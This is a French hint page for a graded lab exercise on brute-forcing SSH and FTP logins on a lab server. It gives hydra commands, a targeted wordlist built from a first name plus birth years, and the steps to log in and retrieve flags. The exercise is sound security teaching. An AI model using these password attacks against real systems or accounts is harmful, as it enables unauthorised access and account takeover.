# Aide — Mission 4 : Brute-force

*Consulter cette page retire 0.5 point sur la note finale.*

En vous appuyant sur ce que vous avez trouvé dans les missions
précédentes (nom d'utilisateur probable en mission 1, services ouverts en
mission 2), tentez de vous authentifier sur un des services réseau du
serveur `10.13.0.20`.

Deux approches à distinguer, selon le service visé :
- un **brute-force ciblé** sur SSH (vous connaissez déjà l'utilisateur,
  vous testez un dictionnaire de mots de passe restreint, construit à
  partir du motif trouvé en mission 1 : « prénom + année de naissance ») ;
- un **brute-force générique** sur FTP (vous ne savez rien a priori, vous
  testez des couples identifiant/mot de passe faibles ou par défaut, avec
  une wordlist classique).

## Brute-force ciblé — SSH

1. **Construire une petite wordlist** à partir du prénom trouvé en
   mission 1 et d'une plage d'années plausible (date de naissance) :
   ```bash
   for year in $(seq 1980 2005); do echo "Julien$year"; done > wordlist_ssh.txt
   ```
   Adaptez la casse et la plage d'années si votre premier essai échoue
   (essayez aussi tout en minuscules : `julien$year`).

2. **Lancer hydra** sur le service SSH, avec le login déjà connu :
   ```bash
   hydra -l jdupont -P wordlist_ssh.txt -t 4 ssh://10.13.0.20
   ```
   - `-l` : un seul login fixe (vous le connaissez déjà).
   - `-P` : fichier de mots de passe à tester.
   - `-t 4` : limite le nombre de tâches parallèles (SSH tolère mal un
     brute-force trop agressif).

3. **Vous connecter avec le mot de passe trouvé** et récupérer le flag :
   ```bash
   ssh jdupont@10.13.0.20
   cat flag.txt
   ```

## Brute-force générique — FTP

1. **Décompresser rockyou si besoin** (wordlist générique de Kali) :
   ```bash
   sudo gunzip -k /usr/share/wordlists/rockyou.txt.gz 2>/dev/null
   ```

2. **Lancer hydra** sur le service FTP, cette fois avec un identifiant
   générique probable :
   ```bash
   hydra -l ftpuser -P /usr/share/wordlists/rockyou.txt -t 4 ftp://10.13.0.20
   ```
   Si l'identifiant n'est pas connu à l'avance, utilisez `-L` avec une
   petite liste d'identifiants courants (`ftpuser`, `ftp`, `anonymous`, …)
   à la place de `-l`.

3. **Vous connecter en FTP** avec les identifiants trouvés et récupérer le
   flag :
   ```bash
   ftp 10.13.0.20
   # Name: ftpuser
   # Password: <mot de passe trouvé>
   ftp> cd ftp
   ftp> get flag.txt
   ftp> bye
   ```
   (ou en une ligne : `lftp -u ftpuser,<motdepasse> ftp://10.13.0.20 -e "cat ftp/flag.txt; bye"`)

**Piste :** chaque service compromis (SSH et FTP) donne un flag différent
— il faut réussir les deux pour valider complètement la mission.
